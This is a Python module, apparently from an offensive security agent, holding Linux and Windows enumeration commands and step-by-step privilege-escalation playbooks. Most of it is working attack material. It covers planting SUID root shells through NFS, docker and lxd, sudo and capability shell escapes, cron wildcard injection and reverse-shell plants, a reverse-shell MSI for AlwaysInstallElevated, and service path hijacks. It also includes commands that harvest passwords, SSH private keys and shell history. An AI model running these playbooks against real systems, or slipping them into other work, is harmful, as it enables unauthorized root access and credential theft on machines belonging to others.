"""Enumeration packs + per-technique privesc playbooks (local, trusted data)."""

ENUM_LINUX = [
    ("identity",   "id; whoami; hostname; pwd"),
    ("os",         "uname -a; head -5 /etc/os-release 2>/dev/null"),
    ("sudo",       "sudo -n -l 2>&1"),
    ("suid",       "find / -perm -4000 -type f 2>/dev/null | head -60"),
    ("sgid",       "find / -perm -2000 -type f 2>/dev/null | head -40"),
    ("caps",       "getcap -r / 2>/dev/null | head -40"),
    ("cron",       "cat /etc/crontab 2>/dev/null; ls -la /etc/cron* 2>/dev/null; crontab -l 2>/dev/null"),
    ("timers",     "systemctl list-timers --all --no-pager 2>/dev/null | head -20"),
    ("units_w",    "find /etc/systemd /lib/systemd /usr/lib/systemd -writable -type f 2>/dev/null | head -20"),
    ("path",       "echo $PATH; ls -ld $(echo $PATH | tr ':' ' ') 2>/dev/null"),
    ("procs",      "ps auxww 2>/dev/null | head -40"),
    ("net",        "ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null"),
    ("users",      "cat /etc/passwd; grep -E 'sudo|wheel|admin|docker|lxd|adm|disk' /etc/group"),
    ("mounts",     "mount | head -30; cat /etc/fstab 2>/dev/null"),
    ("nfs",        "cat /etc/exports 2>/dev/null; showmount -e 127.0.0.1 2>/dev/null; mount | grep -i nfs"),
    ("env_hist",   "env; head -30 /home/*/.bash_history 2>/dev/null"),
    ("creds",      "grep -rIl 'password' /etc /opt /var/www 2>/dev/null | head -20"),
    ("ssh_keys",   "ls -la /home/*/.ssh /root/.ssh 2>/dev/null"),
    ("docker",     "ls -la /var/run/docker.sock 2>/dev/null"),
]

ENUM_WINDOWS = [
    ("identity",   "whoami /all"),
    ("os",         "systeminfo | findstr /B /C:\"OS\" /C:\"System\" /C:\"Hotfix\""),
    ("users",      "net user & net localgroup administrators"),
    ("stored",     "cmdkey /list"),
    ("unattend",   "dir /s /b C:\\unattend.xml C:\\Windows\\Panther\\unattend.xml 2>nul"),
    ("autologon",  "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" 2>nul"),
    ("aie",        "reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul & "
                   "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul"),
    ("unquoted",   "wmic service get name,pathname,startmode | findstr /i /v \"C:\\Windows\" | findstr /i /v \"\\\"\""),
    ("tasks",      "schtasks /query /fo LIST /v | findstr /i \"TaskName Run Author\""),
    ("net",        "netstat -ano | findstr LISTENING"),
    ("dirs",       "dir /a C:\\ & dir /a C:\\Users"),
    ("ps_ver",     "powershell -NoProfile -Command \"$PSVersionTable.PSVersion; Get-Hotfix | Select -First 10\""),
]

PLAYBOOKS = {
    "nfs_no_root_squash": (
        "NFS no_root_squash: root on a client keeps root on the export, so plant a SUID shell.\n"
        "1. cat /etc/exports            # find an export with no_root_squash\n"
        "2. showmount -e <target>       # list exports\n"
        "3. (as root on a client/attack box) mkdir -p /tmp/nfs && mount -t nfs <target>:/<export> /tmp/nfs\n"
        "4. cp /bin/bash /tmp/nfs/bash && chmod 4755 /tmp/nfs/bash   # SUID root via no_root_squash\n"
        "5. (low-priv on target) /<export>/bash -p   # -p preserves euid=0 -> root\n"
        "Note: mounting needs root on the mounting side; do steps 3-4 from your attack box, step 5 on target.\n"
        "Verify: id shows euid=0. Remediation: root_squash on the export."),
    "sudo_gtfo": (
        "sudo misconfig / GTFOBins:\n"
        "1. sudo -n -l                  # NOPASSWD entries, env_keep, LD_PRELOAD\n"
        "2. match the binary at https://gtfobins.github.io/gtfobins/<bin>/ (sudo section)\n"
        "3. examples: sudo vim -c ':!sh'; sudo find . -exec /bin/sh \\; -quit; sudo awk 'BEGIN{system(\"/bin/sh\")}'\n"
        "4. LD_PRELOAD kept: compile a .so with a constructor spawning a shell, sudo LD_PRELOAD=./x.so <allowed>\n"
        "Verify: id -> uid=0."),
    "suid": (
        "SUID/SGID:\n"
        "1. find / -perm -4000 -type f 2>/dev/null   # custom SUID binaries first\n"
        "2. GTFOBins suid section; e.g. SUID bash: bash -p; SUID cp: copy /etc/passwd, craft root user, copy back\n"
        "3. custom binary: strings/ltrace/strace for command injection or PATH-relative calls\n"
        "Verify: id -> euid=0."),
    "capabilities": (
        "File capabilities:\n"
        "1. getcap -r / 2>/dev/null\n"
        "2. cap_setuid+ep on python/perl/ruby: python3 -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'\n"
        "3. cap_dac_read_search: read any file (shadow, keys); cap_net_raw: sniff\n"
        "Verify: id -> uid=0."),
    "cron": (
        "Cron / systemd timers running as root:\n"
        "1. cat /etc/crontab; ls -la /etc/cron.*; systemctl list-timers\n"
        "2. writable script executed by root -> append a reverse shell or SUID-bash plant\n"
        "3. wildcard injection: tar * -> --checkpoint=1 --checkpoint-action=exec=sh shell.sh\n"
        "4. writable PATH dir used by a root cron job -> plant the hijacked binary\n"
        "Verify: wait for the job, then id from the planted shell."),
    "path_hijack": (
        "PATH / service-binary hijack:\n"
        "1. find writable dirs in PATH of a root process/cron: ls -ld $(echo $PATH|tr ':' ' ')\n"
        "2. strings/strace the root binary for relative command calls (e.g. 'service', 'curl')\n"
        "3. plant an executable of that name in the writable dir ahead of the real one\n"
        "Verify: trigger the parent, id from payload."),
    "docker": (
        "docker group / docker.sock:\n"
        "1. id | grep docker; ls -la /var/run/docker.sock\n"
        "2. docker run -v /:/mnt --rm -it alpine chroot /mnt sh   # root on host filesystem\n"
        "3. or plant SUID bash via the mounted host fs\n"
        "Verify: id -> uid=0."),
    "lxd": (
        "lxd group:\n"
        "1. id | grep lxd\n"
        "2. import a tiny alpine image, lxc init <img> privesc -c security.privileged=true\n"
        "3. lxc config device add privesc hostroot disk source=/ path=/mnt/root recursive=true\n"
        "4. lxc start privesc; lxc exec privesc /bin/sh -> chroot /mnt/root\n"
        "Verify: id -> uid=0."),
    "ssh_keys": (
        "SSH keys / creds:\n"
        "1. ls -la /home/*/.ssh /root/.ssh; cat readable id_rsa/id_ed25519\n"
        "2. grep -rIl password /etc /opt /var/www; check .bash_history, env, backups\n"
        "3. reuse found creds: su <user>, ssh -i <key> root@localhost, sudo -S\n"
        "Verify: id after switching user."),
    "kernel": (
        "Kernel LPE (last resort - can crash the box):\n"
        "1. uname -r; cat /etc/os-release\n"
        "2. match version to known LPEs (DirtyPipe CVE-2022-0847, OverlayFS CVE-2023-0386,\n"
        "   Baron Samedit CVE-2021-3156, PwnKit CVE-2021-4034) via web_search source=nvd\n"
        "3. prefer a userspace PoC; compile on target only if a toolchain exists\n"
        "Verify: id -> uid=0. Prefer non-kernel paths first."),
    "always_install_elevated": (
        "Windows AlwaysInstallElevated:\n"
        "1. reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated\n"
        "2. reg query HKLM\\... same key (both must be 1)\n"
        "3. build a reverse-shell MSI; msiexec /quiet /qn /i p.msi\n"
        "Verify: whoami -> nt authority\\system."),
    "unquoted_service": (
        "Windows unquoted service path:\n"
        "1. wmic service get name,pathname,startmode | findstr /i /v C:\\Windows | findstr /i /v '\"'\n"
        "2. find a writable dir in the unquoted path; plant a hijack exe named for a path segment\n"
        "3. sc stop <svc> & sc start <svc> (needs restart rights) or wait for reboot\n"
        "Verify: whoami from the payload."),
}


def playbook(technique=""):
    t = technique.strip().lower()
    if t in PLAYBOOKS:
        return PLAYBOOKS[t]
    return "Unknown technique. Available:\n" + "\n".join(f"- {k}" for k in PLAYBOOKS)
